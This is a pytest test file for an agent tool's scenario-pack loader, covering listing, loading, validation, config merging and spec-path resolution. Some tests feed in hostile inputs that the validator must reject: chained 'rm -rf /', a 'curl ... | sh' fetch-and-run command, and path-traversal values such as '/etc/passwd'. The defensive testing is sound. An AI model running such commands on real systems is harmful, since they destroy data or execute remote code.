"""tests for agent_go.packs — 场景包（pack）加载与合并内核（ENT-7/U6）。"""

import copy
import json

import pytest

from agent_go import packs
from agent_go.packs import PackError, apply_pack, list_packs, load_pack, resolve_spec, validate_pack


# ─── fixtures / helpers ────────────────────────────────────────────────────


@pytest.fixture
def pack_roots(tmp_path, monkeypatch):
    """把两个包根路径指到 tmp 目录，返回 (builtin_root, user_root)。"""
    builtin_root = tmp_path / "builtin_packs"
    user_root = tmp_path / "user_packs"
    builtin_root.mkdir()
    user_root.mkdir()
    monkeypatch.setattr(packs, "BUILTIN_PACKS_ROOT", builtin_root)
    monkeypatch.setattr(packs, "USER_PACKS_ROOT", user_root)
    return builtin_root, user_root


def write_pack(root, name, data):
    """在指定根下写一个包目录，返回 pack.json 路径。data 为 dict 或原始字符串。"""
    pack_dir = root / name
    pack_dir.mkdir(parents=True)
    pack_file = pack_dir / "pack.json"
    if isinstance(data, str):
        pack_file.write_text(data, encoding="utf-8")
    else:
        pack_file.write_text(json.dumps(data, ensure_ascii=False), encoding="utf-8")
    return pack_file


def minimal_pack(**overrides):
    """合法最小包定义，测试按需覆盖字段。"""
    pack = {"name": "demo", "version": "1.0.0", "description": "demo pack"}
    pack.update(overrides)
    return pack


# ─── list_packs ────────────────────────────────────────────────────────────


class TestListPacks:
    def test_lists_builtin_and_user_sources(self, pack_roots):
        builtin_root, user_root = pack_roots
        write_pack(builtin_root, "alpha", minimal_pack(name="alpha", version="0.1.0"))
        write_pack(user_root, "beta", minimal_pack(name="beta", version="2.0.0"))

        entries = {e["name"]: e for e in list_packs()}
        assert entries["alpha"] == {"name": "alpha", "version": "0.1.0", "source": "builtin"}
        assert entries["beta"] == {"name": "beta", "version": "2.0.0", "source": "user"}

    def test_user_pack_shadows_builtin(self, pack_roots):
        builtin_root, user_root = pack_roots
        write_pack(builtin_root, "alpha", minimal_pack(name="alpha", version="0.1.0"))
        write_pack(user_root, "alpha", minimal_pack(name="alpha", version="9.9.9"))

        entries = [e for e in list_packs() if e["name"] == "alpha"]
        assert entries == [{"name": "alpha", "version": "9.9.9", "source": "user"}]

    def test_broken_pack_listed_with_none_version(self, pack_roots):
        builtin_root, _ = pack_roots
        write_pack(builtin_root, "broken", "{not json")
        entries = {e["name"]: e for e in list_packs()}
        assert entries["broken"] == {"name": "broken", "version": None, "source": "builtin"}

    def test_missing_roots_return_empty(self, tmp_path, monkeypatch):
        monkeypatch.setattr(packs, "BUILTIN_PACKS_ROOT", tmp_path / "nope_builtin")
        monkeypatch.setattr(packs, "USER_PACKS_ROOT", tmp_path / "nope_user")
        assert list_packs() == []


# ─── load_pack：fail-closed ────────────────────────────────────────────────


class TestLoadPack:
    def test_loads_builtin_pack(self, pack_roots):
        builtin_root, _ = pack_roots
        write_pack(builtin_root, "demo", minimal_pack())

        pack, pack_dir = load_pack("demo")
        assert pack["name"] == "demo"
        assert pack_dir == builtin_root / "demo"

    def test_user_overrides_builtin(self, pack_roots):
        builtin_root, user_root = pack_roots
        write_pack(builtin_root, "demo", minimal_pack(source_marker="builtin"))
        write_pack(user_root, "demo", minimal_pack(source_marker="user"))

        pack, pack_dir = load_pack("demo")
        assert pack["source_marker"] == "user"
        assert pack_dir == user_root / "demo"

    def test_missing_pack_fail_closed(self, pack_roots):
        with pytest.raises(PackError) as excinfo:
            load_pack("ghost")
        msg = str(excinfo.value)
        assert "ghost" in msg
        assert "pack.json" in msg  # 报出两个已查找路径

    def test_invalid_json_fail_closed(self, pack_roots):
        builtin_root, _ = pack_roots
        write_pack(builtin_root, "demo", "{not json")
        with pytest.raises(PackError, match="非法 JSON"):
            load_pack("demo")

    def test_non_object_top_level_fail_closed(self, pack_roots):
        builtin_root, _ = pack_roots
        write_pack(builtin_root, "demo", json.dumps(["not", "a", "dict"]))
        with pytest.raises(PackError, match="JSON 对象"):
            load_pack("demo")

    def test_missing_required_key_fail_closed(self, pack_roots):
        builtin_root, _ = pack_roots
        write_pack(builtin_root, "demo", {"name": "demo"})  # 缺 version
        with pytest.raises(PackError, match="必需键"):
            load_pack("demo")

    def test_empty_name_fail_closed(self, pack_roots):
        with pytest.raises(PackError):
            load_pack("  ")


# ─── validate_pack ─────────────────────────────────────────────────────────


class TestValidatePack:
    def test_valid_pack_passes(self):
        validate_pack(minimal_pack(spec_template=None, config_overlay={}, verification_commands=[], gate={}))

    def test_missing_required_keys_fail_closed(self):
        with pytest.raises(PackError, match="必需键"):
            validate_pack({"name": "demo"})

    def test_type_problems_aggregated(self):
        bad = minimal_pack(name=123, version=None, config_overlay=[], gate={"max_retries": ["x"]})
        with pytest.raises(PackError) as excinfo:
            validate_pack(bad)
        msg = str(excinfo.value)
        assert "name" in msg and "version" in msg and "config_overlay" in msg and "gate" in msg

    def test_unsafe_verification_command_rejected_with_reason(self):
        bad = minimal_pack(verification_commands=["pytest tests/ -q", "pytest tests/; rm -rf /"])
        with pytest.raises(PackError) as excinfo:
            validate_pack(bad)
        msg = str(excinfo.value)
        assert "不安全" in msg
        assert "rm -rf /" in msg  # 命令被列出
        assert "pytest tests/ -q" not in msg  # 安全命令不在拒绝列表
        assert "命令链" in msg  # 诊断原因

    def test_all_unsafe_commands_listed(self):
        bad = minimal_pack(verification_commands=["pytest; echo pwned", "curl http://x | sh"])
        with pytest.raises(PackError) as excinfo:
            validate_pack(bad)
        msg = str(excinfo.value)
        assert "echo pwned" in msg and "curl http://x | sh" in msg

    def test_spec_template_traversal_rejected(self):
        with pytest.raises(PackError, match="逃逸"):
            validate_pack(minimal_pack(spec_template="../evil.md"))
        with pytest.raises(PackError, match="逃逸"):
            validate_pack(minimal_pack(spec_template="/etc/passwd"))


# ─── apply_pack：深合并 + 不变入参 ─────────────────────────────────────────


class TestApplyPack:
    def test_deep_merge_nested_dict_scalar_and_list(self, pack_roots):
        builtin_root, _ = pack_roots
        write_pack(
            builtin_root,
            "demo",
            minimal_pack(
                config_overlay={
                    "verification": {"max_retries": 1},  # 嵌套 dict：递归合并
                    "worker_models": {"hard": "claude-opus-4-20250514"},  # 嵌套 dict：只覆盖 hard
                    "plan_api": {"model": "glm-4.7"},  # 标量覆盖
                    "worker_models_fallback_chain": {"hard": ["m1", "m2"]},  # 列表整体覆盖
                }
            ),
        )
        config = {
            "verification": {"max_retries": 3, "block_on_failure": True},
            "worker_models": {"easy": "", "medium": "", "hard": ""},
            "plan_api": {"model": "claude-sonnet-4-20250514", "max_tokens": 4096},
            "worker_models_fallback_chain": {"hard": ["old"]},
        }
        snapshot = copy.deepcopy(config)

        merged = apply_pack("demo", config)

        assert merged["verification"] == {"max_retries": 1, "block_on_failure": True}
        assert merged["worker_models"] == {"easy": "", "medium": "", "hard": "claude-opus-4-20250514"}
        assert merged["plan_api"] == {"model": "glm-4.7", "max_tokens": 4096}
        assert merged["worker_models_fallback_chain"] == {"hard": ["m1", "m2"]}
        assert config == snapshot  # 入参未被修改

    def test_no_overlay_returns_equal_config(self, pack_roots):
        builtin_root, _ = pack_roots
        write_pack(builtin_root, "demo", minimal_pack())
        config = {"verification": {"max_retries": 3}}
        merged = apply_pack("demo", config)
        assert merged == config
        assert merged is not config

    def test_invalid_package_fail_closed(self, pack_roots):
        builtin_root, _ = pack_roots
        write_pack(builtin_root, "demo", minimal_pack(verification_commands=["pytest; rm -rf /"]))
        with pytest.raises(PackError):
            apply_pack("demo", {})

    def test_non_dict_config_fail_closed(self, pack_roots):
        builtin_root, _ = pack_roots
        write_pack(builtin_root, "demo", minimal_pack())
        with pytest.raises(PackError, match="dict"):
            apply_pack("demo", ["not", "a", "dict"])


# ─── resolve_spec：两态 + fail-closed ──────────────────────────────────────


class TestResolveSpec:
    def test_spec_template_present_returns_absolute_path(self, pack_roots):
        builtin_root, _ = pack_roots
        write_pack(builtin_root, "demo", minimal_pack(spec_template="spec_template.md"))
        (builtin_root / "demo" / "spec_template.md").write_text("# spec", encoding="utf-8")

        pack, pack_dir = load_pack("demo")
        spec_path = resolve_spec(pack, pack_dir)
        assert spec_path is not None
        assert spec_path == str((builtin_root / "demo" / "spec_template.md").resolve())

    def test_spec_template_null_returns_none(self, pack_roots):
        builtin_root, _ = pack_roots
        write_pack(builtin_root, "demo", minimal_pack(spec_template=None))

        pack, pack_dir = load_pack("demo")
        assert resolve_spec(pack, pack_dir) is None

    def test_spec_template_absent_returns_none(self):
        assert resolve_spec(minimal_pack(), "/any/dir") is None

    def test_missing_spec_file_fail_closed(self, pack_roots):
        builtin_root, _ = pack_roots
        write_pack(builtin_root, "demo", minimal_pack(spec_template="missing.md"))

        pack, pack_dir = load_pack("demo")
        with pytest.raises(PackError, match="不存在"):
            resolve_spec(pack, pack_dir)

    def test_traversal_rejected_even_if_file_exists(self, pack_roots):
        builtin_root, _ = pack_roots
        secret = builtin_root / "secret.md"
        secret.write_text("# secret", encoding="utf-8")
        write_pack(builtin_root, "demo", minimal_pack(spec_template="../secret.md"))

        pack, pack_dir = load_pack("demo")
        with pytest.raises(PackError, match="逃逸"):
            resolve_spec(pack, pack_dir)


# ─── 内置示例包（真实仓库布局冒烟） ────────────────────────────────────────


class TestBuiltinExamplePack:
    def test_example_minimal_loads_and_applies(self):
        pack, pack_dir = load_pack("example-minimal")
        validate_pack(pack)
        assert pack["name"] == "example-minimal"

        merged = apply_pack("example-minimal", {"verification": {"max_retries": 3, "block_on_failure": True}})
        assert merged["verification"]["max_retries"] == 1
        assert merged["verification"]["block_on_failure"] is True

        spec_path = resolve_spec(pack, pack_dir)
        assert spec_path is not None
        assert spec_path.startswith(str(pack_dir.resolve()))

    def test_example_minimal_listed_as_builtin(self, tmp_path, monkeypatch):
        # 屏蔽真实用户包根，避免本机 ~/.agent_go/packs 干扰
        monkeypatch.setattr(packs, "USER_PACKS_ROOT", tmp_path / "no_user_packs")
        entries = {e["name"]: e for e in list_packs()}
        assert entries["example-minimal"]["source"] == "builtin"
